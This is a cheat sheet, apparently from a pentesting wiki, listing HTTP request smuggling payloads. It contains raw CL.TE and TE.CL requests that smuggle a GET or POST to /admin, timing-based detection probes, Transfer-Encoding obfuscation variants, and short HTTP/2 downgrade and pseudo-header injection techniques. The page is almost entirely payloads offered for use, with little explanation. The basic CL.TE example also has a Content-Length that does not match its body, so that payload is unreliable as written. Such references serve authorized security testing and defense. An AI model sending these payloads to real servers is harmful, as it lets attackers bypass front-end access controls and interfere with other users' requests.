---
title: "HTTP Request Smuggling Cheat Sheet: CL.TE, TE.CL and HTTP/2"
description: >-
  HTTP request smuggling examples for CL.TE, TE.CL, obfuscated Transfer-Encoding headers and HTTP/2 translation or message-boundary testing.
icon: shuffle
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# HTTP Smuggling

## HTTP Smuggling — Cheat Sheet

{% hint style="info" %}
**What is HTTP Smuggling?**

HTTP request smuggling occurs when two HTTP processors disagree about where one request ends and the next begins. Examples require byte-accurate framing, compatible connection reuse, and a measurable backend effect; HTTP/2 uses different framing from textual HTTP/1.1.
{% endhint %}

<details open>

<summary>CL.TE (Front: Content-Length, Back: Transfer-Encoding)</summary>

{% code title="Basic CL.TE smuggle to /admin" overflow="wrap" %}
```http
POST / HTTP/1.1\r\nHost: target.com\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\n\r\n
```
{% endcode %}

{% code title="CL.TE detection (differential timing)" overflow="wrap" %}
```http
POST / HTTP/1.1\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG
```
{% endcode %}

</details>

<details open>

<summary>TE.CL (Front: Transfer-Encoding, Back: Content-Length)</summary>

{% code title="Basic TE.CL smuggle to /admin" overflow="wrap" %}
```http
POST / HTTP/1.1\r\nHost: target.com\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n5c\r\nGPOST /admin HTTP/1.1\r\nContent-Length: 15\r\n\r\nx=1\r\n0\r\n\r\n
```
{% endcode %}

{% code title="TE.CL detection" overflow="wrap" %}
```http
POST / HTTP/1.1\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nZ\r\nQ
```
{% endcode %}

</details>

<details open>

<summary>TE.TE (Transfer-Encoding Obfuscation)</summary>

{% code title="Case variation in second header" overflow="wrap" %}
```http
Transfer-Encoding: chunked\r\nTransfer-encoding: cow
```
{% endcode %}

{% code title="Space before colon" overflow="wrap" %}
```text
Transfer-Encoding : chunked
```
{% endcode %}

{% code title="Duplicate TE headers" overflow="wrap" %}
```http
Transfer-Encoding: chunked\r\nTransfer-Encoding: identity
```
{% endcode %}

{% code title="Tab character separator" overflow="wrap" %}
```http
Transfer-Encoding:\tchunked
```
{% endcode %}

{% code title="Newline in value" overflow="wrap" %}
```http
Transfer-Encoding:\nchunked
```
{% endcode %}

{% code title="Header injection to add TE" overflow="wrap" %}
```text
X: x\nTransfer-Encoding: chunked
```
{% endcode %}

</details>

<details open>

<summary>HTTP/2 Techniques</summary>

{% code title="HTTP/2 → HTTP/1.1 downgrade smuggling" overflow="wrap" %}
```text
Send HTTP/2 with injected \r\n in header value
```
{% endcode %}

{% code title="H2 pseudo-header injection" overflow="wrap" %}
```text
:method: GET\r\nTransfer-Encoding: chunked
```
{% endcode %}

{% code title="HTTP/2 tunnel smuggling" overflow="wrap" %}
```text
Use HTTP/2 CONNECT for tunneling
```
{% endcode %}

</details>
